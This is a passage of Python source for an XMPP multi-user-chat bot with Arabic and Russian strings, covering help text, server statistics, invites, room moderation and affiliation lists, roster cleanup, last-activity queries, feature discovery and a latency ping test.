                                reply(type,source, "no ")

def CAPS33(prs, cljid):
  try:
    jid = prs['from'].split('/')
    groupchat = jid[0]
    nick = prs['from'][len(groupchat)+1:]
    try: caps3 = prs
    except: caps3 = ""	    
    if groupchat in GROUPCHATS and nick in GROUPCHATS[groupchat]:
                GROUPCHATS[groupchat][nick]['caps3']=caps3              
  except: pass	                
register_presence_handler(CAPS33)
register(CAPS3, "pres10", 10)
######################################################
######################################################

def help2(type, source, parameters):
 if type == 'groupchat':	
     access_level=str(user_level(source[1]+'/'+source[2], source[1]))
     reply(type,source, source[2]+' : '+'\n'+XCommands[1])	

 else:
     access_level=str(user_level(source[1]+'/'+source[2], source[1]))
 reply('chat', source,XCommands[2]+access_level+XCommands[3])
def help5(type, source, parameters):
        if type == 'groupchat':	
                reply(type,source, source[2]+' : '+'\n'+XCommands[1])	
        reply('chat', source, XFilterHelp[1])	
                
                
                
def helpm(type, source, parameters):
    reply(type, source, source[2]+' : '+XCommands[4])
                

register(help5, XFilterHelp[0], 0)	
register(helpm, XHelp[0], 0)			
register(help2, XCommands[0], 0)

######################################################
######################################################
def helpdarsh(t, s, p):

        if p:
                p=p.split()
                if p[0].lower() == Xacl[0]:
                 if t in ['groupchat']:				
                  reply(t,s,s[2]+' : '+"الرجاء فحص رسائل الخاص لديك") 
                 reply('chat',s,XHelpAcl[0])    
                elif p[0]==xshar7[0]:
                  if t in ['groupchat']:				
                    reply(t,s,s[2]+' : '+"الرجاء فحص رسائل الخاص لديك") 
                  reply('chat',s,s[2]+' : '+xshar7[1])  
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[2]) 
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[3]) 
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[4]) 
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[5]) 
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[6]) 
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[7]) 
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[8]) 
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[9]) 
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[10]) 
                  time.sleep(1)
                  reply('chat',s,s[2]+' : '+xshar7[11]) 
                  return

 
				
        else:

                reply(t,s,s[2]+' : '+'\n'+XCommands[6])



register(helpdarsh, Xdarsh[0], 0)
######################################################
######################################################
# -*- coding: utf-8 -*-
#حالة السيرفر
WHO_JOIN = {}

def stats_handler(t, s, p):
    if not p:
        p=s[3].split('@')[1]
    packet = IQ(CLIENTS[s[3]], 'get')
    query = packet.addElement('query', 'http://jabber.org/protocol/stats')
    query.addElement('stat').__setitem__('name', 'users/total')
    query.addElement('stat').__setitem__('name', 'users/online')
    
    packet.addCallback(stats_result_handler, t, s, p)
    reactor.callFromThread(packet.send, p)

gog=None

def stats_result_handler(t, s, p, x):
    
    global gog
    gog=x
    if x['type'] == 'result':
        query = element2dict(x)['query']
        r = {}
        if not query.children:
            reply(t, s, s[2]+' : '+Xstats[1])
            return
        for i in query.children:
            r[i['name']] = i['value'] 
            units = i['units']							
        reply(t, s, s[2]+' : '+units+" / "+p+Xstats[2]+r.get('users/total', '?')+Xstats[3]+r.get('users/online', '?'))
    elif x['type'] == 'error':
        reply(t, s, s[2]+' : '+Xstats[1])


register(stats_handler, Xstats[0], 11)
######################################################
######################################################
# -*- coding: utf-8 -*-
#دعوة
def hnd_ivite(type, source, parameters):
    if not source[1] in GROUPCHATS:
        reply(type, source, source[2]+' : '+Xinvite[1])
        return
    if not parameters:
        return
    c = str()
    jid = None
    if parameters in GROUPCHATS[source[1]]:
        jid=get_true_jid(source[1]+'/'+parameters)
    else:
        if not parameters.count('@'):
            try:
                for x in MUC_USER[source[1]]:
                    c = x.lower()
                    if c == parameters.lower():
                        jid = MUC_USER[source[1]][x]['jid']
                        break
                if not jid:
                    reply(type, source, source[2]+' : '+Xinvite[2])
                    return
            except:
                reply(type, source, source[2]+' : '+Xinvite[2])
                return
        else:
            jid=parameters
    message = domish.Element(('jabber:client','message'))
    message['to'] = source[1]
    x=message.addElement('x', 'http://jabber.org/protocol/muc#user')
    inv = x.addElement('invite')
    inv['to'] = jid
    inv.addElement('reason').addContent(Xinvite[3]+source[2])
    #print unicode(message.toXml())
    reactor.callFromThread(dd, message, CLIENTS[source[3]])
    reply(type, source, source[2]+' : '+Xinvite[4])

register(hnd_ivite, Xinvite[0], 11)

######################################################
######################################################
#تصفير
def afl_set_(cljid, groupchat, jid):
        iq = domish.Element(('jabber:client', 'iq'))
        iq['type'] = 'set'
        iq['id'] = str(random.randrange(1,999))
        iq['to'] = groupchat
        query = iq.addElement('query', 'http://jabber.org/protocol/muc#admin')
        #for x in jid:
        i = query.addElement('item')
        i['affiliation'] = 'none'
        i['jid'] = jid          		
        reactor.callFromThread(dd, iq, CLIENTS[cljid])
        return	
def muc_answ(c, g, x):
        if x['type']=='result':
                
                query = element2dict(x)['query']
                query = [i.attributes for i in query.children if i.__class__==domish.Element]    
                UNBAN=query
                for x in UNBAN:
                 uu=x['jid']				 
                 afl_set_(c, g, uu)	
				 
def nato55(c, g):
        
                packet = IQ(CLIENTS[c], 'get')
                packet['id'] = 'item'+str(random.randrange(1000, 9999))
                query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
                i = query.addElement('item')
                i['affiliation'] = 'outcast'
                packet.addCallback(muc_answ, c, g)
                reactor.callFromThread(packet.send, g)
                msg(c, g, Xlist2[6])				
def nato66(c, g):
        
                packet = IQ(CLIENTS[c], 'get')
                packet['id'] = 'item'+str(random.randrange(1000, 9999))
                query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
                i = query.addElement('item')
                i['affiliation'] = 'member'
                packet.addCallback(muc_answ, c, g)
                reactor.callFromThread(packet.send, g)  
                msg(c, g, Xlist2[6])	                				
def hnd_656(t, s, p):
        if not s[1] in GROUPCHATS:
                return
        if not p:
                reply(t, s, s[2]+' : '+Xlist2[3])
                return
        if Xlist2[1] in p:		
                        reply(t, s, s[2]+' : '+Xlist2[4])		
                        nato55(s[3], s[1])
                        return						

        elif Xlist2[2] in p:		
                        reply(t, s, s[2]+' : '+Xlist2[5])		
                        nato66(s[3], s[1])
                        return	
        else:		
                        reply(t, s, s[2]+' : '+Xlist2[3])
                        return	
						
register(hnd_656, Xlist2[0], 30)

def hnd_6561(t, s, p):
        if not s[1] in GROUPCHATS:
                return
        if not p:
                reply(t, s, s[2]+' : '+Xlist2[3])
                return
        if Xlist2[1] in p:		
                        reply(t, s, s[2]+' : '+Xlist2[8])
                        for x in GROUPCHATS:
                         nato55(s[3], x)						
                        return						

        elif Xlist2[2] in p:		
                        reply(t, s, s[2]+' : '+Xlist2[9])		
                        for x in GROUPCHATS:
                         nato66(s[3], x)						
                        return	
        else:		
                        reply(t, s, s[2]+' : '+Xlist2[3])
                        return	
						
register(hnd_6561, Xlist2[7], 100)

######################################################
######################################################

def roster_add_admin(jid,cljid):
    p = domish.Element(('jabber:client', 'presence'))
    p['to'] = jid
    p['type'] = ''
    reactor.callFromThread(dd, p, CLIENTS[cljid])
def nato87(cljid):
 for x in GLOBACCESS:
  roster_add_admin(x,cljid)   
register_stage0_init(nato87)
Roster_del = {}	
def afl_set_1(jid,cljid):

    if jid in GLOBACCESS:
        return
		
    q = domish.Element(('jabber:client', 'iq'))
    q['type'] = 'set'
    q['id'] = str(random.randrange(1,999))
    query = q.addElement('query', 'jabber:iq:roster')
    i = query.addElement('item')
    i['jid'] = unicode(jid)
    i['subscription'] = 'remove'
    reactor.callFromThread(dd, q, CLIENTS[cljid])
    if not jid in Roster_del:    	
      Print('remove: '+unicode(jid), color_bright_blue)  	  
      Roster_del[jid]={}	  

    	
def roster_new(cljid,x):

    if x['type']=='result':
        query = element2dict(x)['query']
        query = [i.attributes for i in query.children if i.__class__==domish.Element]
        if not cljid in ROSTER:
            ROSTER[cljid] = {}		
        for c in query:		  	
         yy=c['jid']
         afl_set_1(yy,cljid)		 
         			 	                   				 
def nato5566(cljid):
    packet = IQ(CLIENTS[cljid], 'get')
    packet.addElement('query', 'jabber:iq:roster')
    packet.addCallback(roster_new, cljid)
    reactor.callFromThread(packet.send, cljid)        
register_stage0_init(nato5566)	
# -*- coding: utf-8 -*-

def idle_handler(typ, ss, pp):
    if not pp:
        pp=ss[3].split('@')[1]
    jids = pp
    packet = IQ(CLIENTS[ss[3]], 'get')
    packet.addElement('query', 'jabber:iq:last')
    packet.addCallback(idle_result_handler, typ, ss, pp)
    reactor.callFromThread(packet.send, jids)

def idle_result_handler(typ, ss, pp, x):
    if x['type']=='result':
        t=x.children[0].getAttribute('seconds')
        if not t:
            reply(t, ss, XDomainTime[1])
            return
        reply(typ, ss, pp+XDomainTime[2]+timeElapsed(int(t)))
    else:
        reply(typ, ss, XDomainTime[3])


def last_handler(t, s, p):
    if not p:
        reply(t, s, s[2]+' : '+XUserTime[1])
        return
    to = p
    i = 0
    if s[1] in GROUPCHATS.keys() and p in GROUPCHATS[s[1]]:
        to = s[1]+'/'+p
        i = 1
    iq = IQ(CLIENTS[s[3]], 'get')
    iq['to'] = to
    iq.addElement('query', 'jabber:iq:last')
    iq.addCallback(last_result_handler, t, s, p, i)
    reactor.callFromThread(iq.send, to)

def last_result_handler(t, s, p, i, x):
    tim=0
    rep=''
    if x['type']=='result':
        try: tim=x.children[0]['seconds']
        except:
            for c in x.elements():
                tim=c.getAttribute('seconds')
                if tim:
                    break
        rep+=u' '+p+u' <iq:last> - '+timeElapsed(int(tim))+XUserTime[3]
    else:
        rep+=XUserTime[2]
    if i:
        try: rep+=XUserTime[4]+timeElapsed(time.time()-GROUPCHATS[s[1]][p]['idle'])+XUserTime[3]
        except: pass
    reply(t, s, s[2]+' : '+rep)

LAST_IQ_ALL = {}


def lastall_result_handler(t, s, m, x):
    global LAST_IQ_ALL
    if not s[1] in LAST_IQ_ALL:
        LAST_IQ_ALL[s[1]]={'live':[],'died':[],'none':[]}
    if x['type']=='result':
        try: tim=x.children[0]['seconds']
        except:
            for c in x.elements():
                tim=c.getAttribute('seconds')
                if tim:
                    break
        if int(tim)<200:
            if not m in LAST_IQ_ALL[s[1]]['live']:
                LAST_IQ_ALL[s[1]]['live'].append(m)
        else:
            if not m in LAST_IQ_ALL[s[1]]['died']:
                LAST_IQ_ALL[s[1]]['died'].append(m)
    else:
        LAST_IQ_ALL[s[1]]['none'].append(m)



register(idle_handler, XDomainTime[0], 11)
register(last_handler, XUserTime[0], 11)

######################################################
######################################################
# -*- coding: utf-8 -*-

def handler_spisok_iq(type, source, parameters):
        if not source[1] in GROUPCHATS: return
        if not parameters:
                reply(type,source,Xlist[2])
                return
        body=parameters.lower()
        nick = source[2]
        groupchat=source[1]
        afl=''
        if body.count(Xlist[3])>0:
                afl='owner'
        elif body.count(Xlist[4])>0:
                afl='admin'
        elif body.count(Xlist[5])>0:
                afl='member'
        elif body.count(Xlist[6])>0:
                afl='outcast'
        if afl=='':
                return
        packet = IQ(CLIENTS[source[3]], 'get')
        packet['id'] = 'item'+str(random.randrange(1000, 9999))
        query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
        i = query.addElement('item')
        i['affiliation'] = afl
        packet.addCallback(handler_sp_answ, type, source)
        reactor.callFromThread(packet.send, groupchat)


def handler_sp_answ(type, source, x):
        rep, n = '', 0
        if x['type']=='result':
                query = element2dict(x)['query']
                query = [i.attributes for i in query.children if i.__class__==domish.Element]
                if not query:
                        reply(type, source, source[2]+' : '+Xlist[8])
                        return
                for c in query:
                        n+=1
                        rep+=str(n)+') '+c['jid']+'\n'
        else:
                reply(type,source,Xlist[8])
                return
        if type in ['groupchat']:
                reply('groupchat', source, Xlist[9]+str(n)+')')
        reply('private', source, Xlist[7]+str(n)+':\n'+rep)
	
register(handler_spisok_iq, Xlist[0], 20)
register(handler_spisok_iq, Xlist[1], 20)

######################################################
######################################################
# -*- coding: utf-8 -*-
#مجموعة اوانر الادمن
from twisted.internet.reactor import callFromThread
import datetime

TRAF_FROM_MUC = {}

bot_start = str(datetime.datetime.today())[:-7]

def moderate_set(t, s, p, jn, jid_nick, ra, set_to, reason):
    d = moderate(s, jn, jid_nick, ra, set_to, reason)
    d.addCallback(moderate_result_handler, t, s, p)
def moderate_set1(t, s, p, jn, jid_nick, ra, set_to, reason):
    d = moderate(s, jn, jid_nick, ra, set_to, reason)
def moderate_result_handler(x, t, s, p):
    if x['type'] == 'result': reply(t, s, s[2]+' : '+Xadmin[10])
    else: reply(t, s, s[2]+' : '+Xadmin[11])

def moderate(s, jn, jid_nick, ra, set_to, reason=None):
    if not reason:
        try: reason = get_bot_nick(s[1])
        except: reason = ''
    packet = IQ(CLIENTS[s[3]], 'set')
    query = packet.addElement('query', 'http://jabber.org/protocol/muc#admin')
    i = query.addElement('item')
    i[jn] = jid_nick
    i[ra] = set_to
    i.addElement('reason').addContent(reason)
    d = Deferred()
    packet.addCallback(d.callback)
    reactor.callFromThread(packet.send, s[1])
    return d

def ban(cljid, groupchat, jid):
    room_access(cljid, groupchat, 'affiliation', 'outcast', 'jid', jid)

def unban(cljid, groupchat, jid):
    room_access(cljid, groupchat, 'affiliation', 'none', 'jid', jid)

def room_access3(cljid, groupchat, aff_role, par_one, jid_nick, par_two):
    q = domish.Element(('jabber:client', 'iq'))
    q['type'] = 'set'
    q['id'] = str(random.randrange(1,999))
    q['to'] = groupchat
    query = q.addElement('query', 'http://jabber.org/protocol/muc#admin')
    i = query.addElement('item')
    i[aff_role] = par_one
    i[jid_nick] = par_two
    reactor.callFromThread(dd, q, CLIENTS[cljid])

def hnd_unban(t, s, p):
    if not s[1] in GROUPCHATS or not p: return
    jid = p
    if p in GROUPCHATS[s[1]]:
        jid = GROUPCHATS[s[1]][p]['jid']
    moderate_set(t, s, jid, 'affiliation', 'none', 'jid', jid, s[2])
    #reply(type, source, u'تم ;-)')
def hnd_ban(type, source, parameters):
        groupchat = source[1]
        sp=parameters.split()
        if not parameters:
                reply(type, source, source[2]+' : '+Xadmin[9])
                return
        else:
                if not parameters.count('@'):
                        nick = sp[0]
                        if GROUPCHATS.has_key(source[1]):
                                if not nick in GROUPCHATS[groupchat]:
                                        reply(type, source, source[2]+' : '+Xadmin[9])
                                        return
                                else:
                                        if parameters.count(' ') and parameters.count(' '):
                                         jid = GROUPCHATS[source[1]][sp[0]]['jid']
                                         moderate_set(type, source, parameters, 'affiliation', 'outcast', 'jid', jid, sp[1])
                                         return										
                                        else:										
                                         jid = GROUPCHATS[source[1]][parameters]['jid']
                                         moderate_set(type, source, parameters, 'affiliation', 'outcast', 'jid', jid, Xadmin[15]+Xadmin[16]+source[2])
                                         return
                else:
                        jid = parameters
                        moderate_set(type, source, parameters, 'affiliation', 'outcast', 'jid', jid, Xadmin[16]+source[2])
                        return

def hnd_member(type, source, parameters):
    if not source[1] in GROUPCHATS:
        return
    if parameters:
        jid = parameters
        if parameters in GROUPCHATS[source[1]]:
            jid = get_true_jid(source[1]+'/'+parameters)
        moderate_set(type, source, parameters, 'affiliation', 'member', 'jid', jid, source[2])
        #reply(type, source, u'تم ;-)')
    else:
        reply(type, source, source[2]+' : '+Xadmin[9])   
def hnd_participant(type, source, parameters):	
        if not source[1] in GROUPCHATS:
                return
        if not parameters:
                reply(type, source, source[2]+' : '+Xadmin[9]) 		
        if parameters:
                if parameters.count('@') and parameters.count('.'):
                        moderate_set(type, source, parameters, 'role', 'participant', 'jid', parameters, source[2])	
                else:
                        moderate_set(type, source, parameters, 'role', 'participant', 'nick', parameters, source[2])		

def hnd_kick(type, source, parameters):
 sp=parameters.split() 
 if not source[1] in GROUPCHATS:
                return
 if not parameters:
                reply(type, source, source[2]+' : '+Xadmin[9]) 		
 if parameters:
                if parameters.count('@') and parameters.count('.'):
                        moderate_set(type, source, parameters, 'role', 'none', 'jid', parameters, Xadmin[15]+Xadmin[17]+source[2])
                else:
                 if parameters.count(' ') and parameters.count(' '):		
                  moderate_set(type, source, sp[0], 'role', 'none', 'nick', sp[0], sp[1]) 
                  return				  
                 else:				  
                  moderate_set(type, source, parameters, 'role', 'none', 'nick', parameters, Xadmin[15]+Xadmin[17]+source[2]) 
 
def hnd_visitor(type, source, parameters):
        if not source[1] in GROUPCHATS:
                return
        if not parameters:
                reply(type, source, source[2]+' : '+Xadmin[9]) 		
        if parameters:
                if parameters.count('@') and parameters.count('.'):
                        moderate_set(type, source, parameters, 'role', 'visitor', 'jid', parameters, source[2])
                else:
                        moderate_set(type, source, parameters, 'role', 'visitor', 'nick', parameters, source[2])
                        moderate_set1(type, source, parameters, 'affiliation', 'none', 'nick', parameters, source[2])
                        reply(type, source, source[2]+' : '+Xadmin[19]) 					
def hnd_owner(type, source, parameters):
        if not source[1] in GROUPCHATS:
                return
        if not parameters:
                reply(type, source, source[2]+' : '+Xadmin[9]) 		
        if parameters:
                if parameters.count('@') and parameters.count('.'):
                        moderate_set(type, source, parameters, 'affiliation', 'owner', 'jid', parameters, source[2])
                else:
                        moderate_set(type, source, parameters, 'affiliation', 'owner', 'nick', parameters, source[2])
def hnd_admin(type, source, parameters):
        if not source[1] in GROUPCHATS:
                return
        if not parameters:
                reply(type, source, source[2]+' : '+Xadmin[9]) 			
        if parameters:
                if parameters.count('@') and parameters.count('.'):
                        moderate_set(type, source, parameters, 'affiliation', 'admin', 'jid', parameters, source[2])
                else:
                        moderate_set(type, source, parameters, 'affiliation', 'admin', 'nick', parameters, source[2])			
		
			
register(hnd_owner, Xadmin[6], 30)	
register(hnd_admin, Xadmin[7], 30)			
register(hnd_unban, Xadmin[8], 20)
register(hnd_ban, Xadmin[0], 20)
register(hnd_ban, Xadmin[5], 20)
register(hnd_participant, Xadmin[18], 20)
register(hnd_kick, Xadmin[1], 20)
register(hnd_kick, Xadmin[4], 20)
register(hnd_visitor, Xadmin[2], 20)
#register(hnd_member, 'عضوˆ', 20)
register(hnd_member, Xadmin[3], 20)

######################################################
######################################################
# -*- coding: utf-8 -*-
	
def nkt(type, source, parameters):
        replies = Xslam[72]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
			


register(nkt, Xslam[69], 0)
register(nkt, Xslam[70], 0)
register(nkt, Xslam[71], 0)
######################################################
######################################################
# -*- coding: utf-8 -*-

#e = threading.Event()
#e.wait()
#USER_PING_FILE = 'rooms-data/user_ping.py'

#initialize_file(USER_PING_FILE, '{}')


TURBO_PING = {}

features = {'http://jabber.org/protocol/activity':'XEP-0108: User Activity',
            'http://jabber.org/protocol/address':'XEP-0033: Extended Stanza Addressing',
            'http://jabber.org/protocol/amp':'XEP-0079: Advanced Message Processing',
            'http://jabber.org/protocol/bytestreams':'XEP-0065: SOCKS5 Bytestreams',
            'http://jabber.org/protocol/caps':'XEP-0115: Entity Capabilities',
            'http://jabber.org/protocol/chatstates':'XEP-0085: Chat State Notifications',
            'http://jabber.org/protocol/commands':'XEP-0050: Ad-Hoc Commands',
            'http://jabber.org/protocol/compress':'XEP-0138: Stream Compression',
            'http://jabber.org/protocol/disco':'XEP-0030: Service Discovery',
            'http://jabber.org/protocol/feature-neg':'XEP-0020: Feature Negotiation',
            'http://jabber.org/protocol/geoloc':'XEP-0080: User Geolocation',
            'http://jabber.org/protocol/http-auth':'XEP-0072: SOAP Over XMPP',
            'http://jabber.org/protocol/httpbind':'XEP-0124: Bidirectional-streams Over Synchronous HTTP',
            'http://jabber.org/protocol/ibb':'XEP-0047: In-Band Bytestreams',
            'http://jabber.org/protocol/mood':'XEP-0107: User Mood',
            'http://jabber.org/protocol/muc':'XEP-0045: Multi-User Chat',
            'http://jabber.org/protocol/offline':'XEP-0013: Flexible Offline Message Retrieval',
            'http://jabber.org/protocol/physloc':'XEP-0080: User Geolocation',
            'http://jabber.org/protocol/pubsub':'XEP-0060: Publish-Subscribe',
            'http://jabber.org/protocol/rosterx':'XEP-0144: Roster Item Exchange',
            'http://jabber.org/protocol/sipub':'XEP-0137: Publishing SI Requests',
            'http://jabber.org/protocol/soap':'XEP-0072: SOAP Over XMPP',
            'http://jabber.org/protocol/waitinglist':'XEP-0130: Waiting Lists',
            'http://jabber.org/protocol/xhtml-im':'XEP-0071: XHTML-IM',
            'http://jabber.org/protocol/xdata-layout':'XEP-0141: Data Forms Layout',
            'http://jabber.org/protocol/xdata-validate':'XEP-0122: Data Forms Validation',
            'ipv6':'Support of IPv6',
            'jabber:client':'RFC 3921: XMPP IM',
            'jabber:component:accept':'XEP-0114: Existing Component Protocol',
            'jabber:component:connect':'XEP-0114: Existing Component Protocol',
            'jabber:iq:auth':'XEP-0078: Non-SASL Authentication',
            'jabber:iq:browse':'XEP-0011: Jabber Browsing',
            'jabber:iq:gateway':'XEP-0100: Gateway Interaction',
						'jabber:iq:last':															'XEP-0012: Last Activity',
						'jabber:iq:oob':															'XEP-0066: Out of Band Data',
						'jabber:iq:pass':															'XEP-0003: Proxy Accept Socket Service',
						'jabber:iq:privacy':													'RFC 3921: XMPP IM',
						'jabber:iq:private':													'XEP-0049: Private XML Storage',
						'jabber:iq:register':													'XEP-0077: In-Band Registration',
						'jabber:iq:roster':														'RFC 3921: XMPP IM',
						'jabber:iq:rpc':															'XEP-0009: Jabber-RPC',
						'jabber:iq:search':														'XEP-0055: Jabber Search',
						'jabber:iq:time':															'XEP-0202: Entity Time',
						'jabber:iq:version':													'XEP-0092: Software Version',
						'jabber:server':															'RFC 3921: XMPP IM',
						'jabber:x:data':															'XEP-0004: Data Forms',
						'jabber:x:delay':															'XEP-0203: Delayed Delivery',
						'jabber:x:encrypted':													'XEP-0027: Current OpenPGP Usage',
						'jabber:x:event':															'XEP-0022: Message Events',
						'jabber:x:expire':														'XEP-0023: Message Expiration',
						'jabber:x:oob':																'XEP-0066: Out of Band Data',
						'jabber:x:roster':														'XEP-0093: Roster Item Exchange',
						'jabber:x:signed':														'XEP-0027: Current OpenPGP Usage',
						'urn:xmpp:delay':															'XEP-0203: Delayed Delivery',
						'urn:xmpp:ping':															'XEP-0199: XMPP Ping',
						'urn:xmpp:receipts':													'XEP-0199: XMPP Ping',
						'urn:xmpp:ssn':																'XEP-0155: Stanza Session Negotiation',
	    'urn:xmpp:time':'XEP-0202: Entity Time',
            'vcard-temp':'XEP-0054: vcard-temp'}

def hnd_disco_info(t, s, p):
    if not p:
        return
    if s[1] in GROUPCHATS and p in GROUPCHATS[s[1]].keys():
        p = s[1]+'/'+p
    packet = IQ(CLIENTS[s[3]], 'get')
    packet.addElement('query', 'http://jabber.org/protocol/disco#info')
    packet.addCallback(disco_info_answ, t, s, p)
    reactor.callFromThread(packet.send, p)


def disco_info_answ(t, s, p, x):
    cat = ''
    info = 1
    rep = ''
    client = 0

    
    if x['type'] == 'result':
        
        try:
            cat = x.children[0].children[0].attributes['category']
            if cat in ['client']:
                client = 1
        except:
            client = 1
        if client:
            try:
                list = [c.attributes for c in element2dict(x)['query'].children if hasattr(c, 'attributes')]
                if list[0].get('category','')=='client':
                    rep+=u'Фичи клиента '+str(len(list)-1)+':\n'
                    for c in list[1:]:
                        a = c.get('var','').__str__()
                        rep+=(a if not a in features else features[a])+'\n'
                    info = [c for c in x.children[0].elements() if c.uri == 'jabber:x:data']
                    info = ([] if not info else info[0])
                    if info and info.children:
                        
                        for m in info.children:
                            try:
                                i = element2dict(m)['value'].__str__()
                                if not i.isspace():
                                   
                                    
                                    rep+= m.attributes['var']+': '+i+'\n'
                            except: pass
                    reply(t, s, s[2]+' : '+rep)
            except:
                raise
                reply(t, s, s[2]+' : '+u'Глюк')
                return
        if cat in ['server','pubsub']:
            list = [c.attributes.get('var',None) for c in x.children[0].children if c.attributes.get('var',None)]
            reply(t, s, s[2]+' : '+u'Фичи сервера '+str(len(list))+':\n'+'\n'.join([(x if not x in features else features[x]) for x in list]))
        elif cat == 'conference':
            rep+=x.children[0].children[0].attributes.get('name','')+'\n'

            list = [c.attributes.get('var',None) for c in x.children[0].children if c.attributes.get('var',None)]
            rep+=', '.join(list); rep+='\n'
            info = [c for c in x.children[0].elements() if c.uri == 'jabber:x:data']
            info = ([] if not info else info[0])
            if info and info.children:
                for x in info.children:
                    try:
                        i = element2dict(x)['value'].__str__()
                        if not i.isspace():
                            rep+= x.attributes['label']+': '+i+'\n'
                    except: pass
            rep+=''
            reply(t, s, s[2]+' : '+rep)
        
    else:
        reply(t, s, s[2]+' : '+u'Не судьба')#390 41 22

#register_command_handler(hnd_disco_info, 'инфо', ['все'], 0, 'Информация о сервере,конференции или нике, улучшеный аналог команды фичи.', 'инфо <jid>', ['инфо mafiozo.in'])


def hnd_turbo_info(t, s, p):
    rep = str()
    if TURBO_PING:
        if not p:
            reply(t, s, s[2]+' : '+'\n'.join([str(TURBO_PING.keys().index(x)+1)+') '+x for x in TURBO_PING.keys()])+u'\nВыберите номер')
            return
        if p and p.isdigit() and len(TURBO_PING)>=int(p)-1:
            reply(t, s, s[2]+' : '+'\n'+', '.join([str(x) for x in TURBO_PING[TURBO_PING.keys()[int(p)-1]]['jid']]))
    else:
        reply(t, s, s[2]+' : '+u'Пусто')

TRB_BUF = {}

#sh = None

P_VAR = {'jid':[0,3,6,9,12,15,18],'bot':[1,4,7,10,13,16,19],'s2s':[2,5,8,11,14,17,20]}

def hnd_turboping(t, s, p):
    global TURBO_PING
    global TURBO_SERVER
    global TURBO_S2S
    global P_VAR


    usr = get_true_jid(s)

    if p and not p in GROUPCHATS.get(s[1],[]) and (p.count(' ') or not p.count('.')):
        p = ''

    if usr in TRB_BUF.keys():
        reply(t, s, s[2]+' : '+Xping[2])
        return

    TRB_BUF[usr] = time.time()

    def errping(x, t, s, jid, i):
        out = 'ممممم'

        ##print jid
        
        try:
            err = re.findall('\'(.*?)\'',x.getErrorMessage())
            if not err:
                err = x.getErrorMessage()
            else:
                err = err[0]
        except:
            err = str()
        if get_true_jid(s) in TRB_BUF:
            if err and err=='IQ timed out':
                if jid.split('/')[0]==s[3]:
                    reply(t, s, s[2]+' : '+Xping[3])
                    
                else:
                    reply(t, s, s[2]+' : '+Xping[4])
            else:
                reply(t, s, s[2]+' : '+Xping[5]+str(round(time.time()-i, 3))+Xping[6])
        try: del TRB_BUF[get_true_jid(s)]
        except: pass

    def turboping_handler(x, jid, i, type, s):
        if not hasattr(x, '__getitem__'):
            return
        if x['type'] == 'result':
            t = time.time()

            if int(x['id'])==0:
                reply(type, s, s[2]+' : '+Xping[7]+str(round(t-i, 3))+Xping[8])
				                 

            if int(x['id']) in P_VAR['bot']:#range(11, 16):
                TURBO_PING[jid]['bot'].append(round(t-i, 3))
            if int(x['id']) in P_VAR['s2s']:
                TURBO_PING[jid]['s2s'].append(round(t-i, 3))
            if int(x['id']) in P_VAR['jid']:
                TURBO_PING[jid]['jid'].append(round(t-i, 3))
        else:
            ERROR={'400':Xdisco[5],'401':Xdisco[5],'402':Xdisco[5],'403':Xdisco[5],'404':Xdisco[5],'405':Xdisco[5],'406':Xdisco[5],'407':Xdisco[5],'408':Xdisco[5],'409':Xdisco[5],'500':Xdisco[5],'501':Xdisco[5],'503':Xdisco[5],'504':Xdisco[5]}
            if x['type'] == 'error':
                try: del TRB_BUF[get_true_jid(s)]
                except: pass
                try: code = [c['code'] for c in x.children if (c.name=='error')]
                except: code = []
                if ' '.join(code) in ERROR: add=ERROR[' '.join(code)]
                reply(type, s, s[2]+' : '+Xping[9]+' '.join(code)+' '+add)
        
    
    if s[0].isdigit():
        reply(t, s, s[2]+' : '+Xping[10])
        return
    jid = s[1]+'/'+s[2]
    if p:
        jid = p
        if s[1] in GROUPCHATS and p in GROUPCHATS[s[1]]:
            jid = s[1]+'/'+p

    TURBO_PING[jid]={'jid':[],'bot':[],'s2s':[]}
    
    #reply(t, s, s[2]+' : '+u'Тестирование займет несколько минут')
    tojid = ''
    srv = ''
    smb = ''
    inmuc = False
    for x in range(20):

        if not usr in TRB_BUF.keys():
            return

        tojid = jid
        
        if x in P_VAR['s2s']:
            if jid.count('@'):
                smb = '@'
                if jid.count('@conference.'):
                    smb = '@conference.'
                    inmuc = True
                    tojid = s[1]+'/'+get_bot_nick(s[1])
                else:
                    tojid = jid.split(smb)[1]
                    if tojid.count('/'):
                        tojid = tojid.split('/')[0]
                srv = tojid
                
            else:
                break
        if x in P_VAR['bot']:#range(11, 16):
            tojid = s[3]+'/'+BoTRiS
        
        packet = xmlstream.IQ(CLIENTS[s[3]], 'get')
        packet.timeout = 120
        packet['id'] = str(x)
        packet['to'] = tojid
        ##print tojid,x
        packet.addElement('query', 'jabber:iq:version')
        #packet.addCallback(turboping_handler, jid, time.time())
        #reactor.callFromThread(packet.send, tojid)
        def sender(packet, jid, t, s, tojid):
            ts = time.time()
            d = packet.send()
            d.addErrback(errping, t, s, tojid, ts)
            d.addCallback(turboping_handler, jid, ts, t, s)
        reactor.callFromThread(sender, packet, jid, t, s, tojid)
        time.sleep(3)
    tt = time.time()
    while len(TURBO_PING[jid]['jid'])+len(TURBO_PING[jid]['bot'])+len(TURBO_PING[jid]['s2s'])<19:
        if time.time()-tt<160:
            time.sleep(1)
            pass
        break
    if len(TURBO_PING[jid]['jid'])<3:
        if usr in TRB_BUF.keys():
            del TRB_BUF[usr]
            reply(t, s, s[2]+' : '+Xping[11])
        return
    try:
        l = getMedian(TURBO_PING[jid]['jid'])
        bot = min(TURBO_PING[jid]['bot'])#getMedian(TURBO_PING[jid]['bot'])
    except:
        if usr in TRB_BUF.keys():
            del TRB_BUF[usr]
            reply(t, s, s[2]+' : '+u'..')
        return
    s2s = 0
    if len(TURBO_PING[jid]['s2s'])>2:
